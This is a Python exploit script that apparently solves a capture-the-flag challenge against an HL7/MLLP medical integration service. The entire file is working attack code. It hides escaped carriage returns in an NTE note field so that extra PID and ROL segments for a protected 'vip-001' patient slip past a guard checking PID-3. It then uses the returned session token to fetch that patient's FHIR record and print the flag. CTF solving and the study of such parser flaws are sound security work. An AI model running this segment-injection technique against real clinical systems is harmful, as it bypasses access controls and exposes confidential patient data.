#!/usr/bin/env python3
import socket, time, re, urllib.request
HOST, PORT = "ctf.schlisa.org", 32551
API = "https://medbridge.ctf.schlisa.org"


def mllp(msg):
    s = socket.create_connection((HOST, PORT), timeout=10)
    s.sendall(b"\x0b" + msg.replace("\n", "\r").encode() + b"\x1c\r")
    d = b""
    s.settimeout(5)
    try:
        while not d.endswith(b"\x1c\r"):
            c = s.recv(4096)
            if not c:
                break
            d += c
    except Exception:
        pass
    s.close()
    return d.decode().replace("\r", "\n")


# Guard checks raw PID-3 (pat-100 = allowed). Parser decodes \X0D\ in NTE-3 into CRs
# afterwards, re-splitting into extra PID (vip-001) and ROL (ATTENDING) segments.
msg = ("MSH|^~\\&|APP|FAC|MB|SE|20261212010000||ADT^A01|C4|P|2.5\n"
       "EVN|A01|20261212010000\n"
       "PID|1||pat-100^^^HOSP^MR||Carter^John\n"
       "NTE|1||x\\X0D\\PID|1||vip-001^^^HOSP^MR\\X0D\\ROL|1|AD|ATTENDING^Attending Physician")
ack = mllp(msg)
tok = re.search(r"session=(\w+)", ack).group(1)
time.sleep(1)
req = urllib.request.Request(API + "/fhir/Patient/vip-001", headers={"X-MedBridge-Session": tok})
body = urllib.request.urlopen(req).read().decode()
print(re.search(r"LISATHON\{[^}]*\}", body).group(0))
